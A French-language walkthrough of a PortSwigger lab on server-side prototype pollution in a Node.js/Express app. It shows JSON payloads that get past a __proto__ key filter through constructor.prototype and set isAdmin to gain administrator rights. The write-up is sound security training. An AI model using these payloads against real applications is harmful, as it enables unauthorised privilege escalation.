---
icon: code-branch
---

# Contournement de filtres pour la prototype pollution côté serveur

### Bypassing flawed input filters for server-side prototype pollution

{% embed url="https://portswigger.net/web-security/prototype-pollution/server-side/lab-bypassing-flawed-input-filters-for-server-side-prototype-pollution" %}

#### Contexte du lab

* Application **Node.js / Express**.
* Vulnérable à la **prototype pollution côté serveur** car elle **fusionne** (merge) des données contrôlées par l’utilisateur dans un objet JavaScript côté serveur.
* Objectif :
  1. Trouver une **source** de pollution permettant d’ajouter des propriétés à `Object.prototype`.
  2. Trouver une **gadget property** pour **élever les privilèges**.
  3. Accéder au panneau admin et supprimer l’utilisateur **carlos**.
* Identifiants : `wiener:peter`

<figure><img src="../../.gitbook/assets/{94E65A9B-DA6C-4AAE-840C-D0130BFCB008}.png" alt=""><figcaption></figcaption></figure>

#### Point d’entrée observé

Un formulaire permet de **modifier l’adresse**. La requête envoie un JSON similaire à :

```json
{
  "address_line_1": "Wiener HQ",
  "address_line_2": "One Wiener Way",
  "city": "Wienerville",
  "postcode": "BU1 1RP",
  "country": "UK",
  "sessionId": "RjHfZpyF4P9ySwtNTEcrHi3fzDf7lj7b"
}
```

La réponse indique un statut du type :

* `isAdmin: false`

<figure><img src="../../.gitbook/assets/{F52C0025-3286-4532-83FD-19EAF785DCD4}.png" alt=""><figcaption></figcaption></figure>

#### Problème : filtre sur `__proto__`

L’application **bloque** la clé `__proto__`, ce qui empêche une pollution directe via cette propriété.

{% embed url="https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Prototype%20Pollution#prototype-pollution-via-json-input" %}

#### Bypass du filtre : chemin `constructor.prototype`

Au lieu d’utiliser `__proto__`, on passe par :

* `constructor` → `prototype`

Payload de test (preuve de concept) :

```json
{
    "constructor": {
        "prototype": {
            "foo": "bar",
            "json spaces": 10
        }
    }
}
```

Ce payload est accepté, ce qui confirme que le filtre est contournable

#### Escalade : pollution de `isAdmin`

On remplace `foo` par une propriété utile pour le lab, ici `isAdmin` :

```json
"constructor": {
        "prototype": {
            "isAdmin": "true",
            "json spaces": 10
        } 
}
```

Le serveur l’accepte, et l’état côté application bascule : **on devient administrateur**

<figure><img src="../../.gitbook/assets/image (90).png" alt=""><figcaption></figcaption></figure>

#### Résultat obtenu

* Contournement du filtre sur `__proto__` via `constructor.prototype`.
* Ajout d’une propriété globale (`Object.prototype.isAdmin = "true"`).
* L’application traite ensuite l’utilisateur comme **admin**.

<figure><img src="../../.gitbook/assets/{C8EDA161-637F-45A9-BA7E-1CDEDBDAA974}.png" alt=""><figcaption></figcaption></figure>
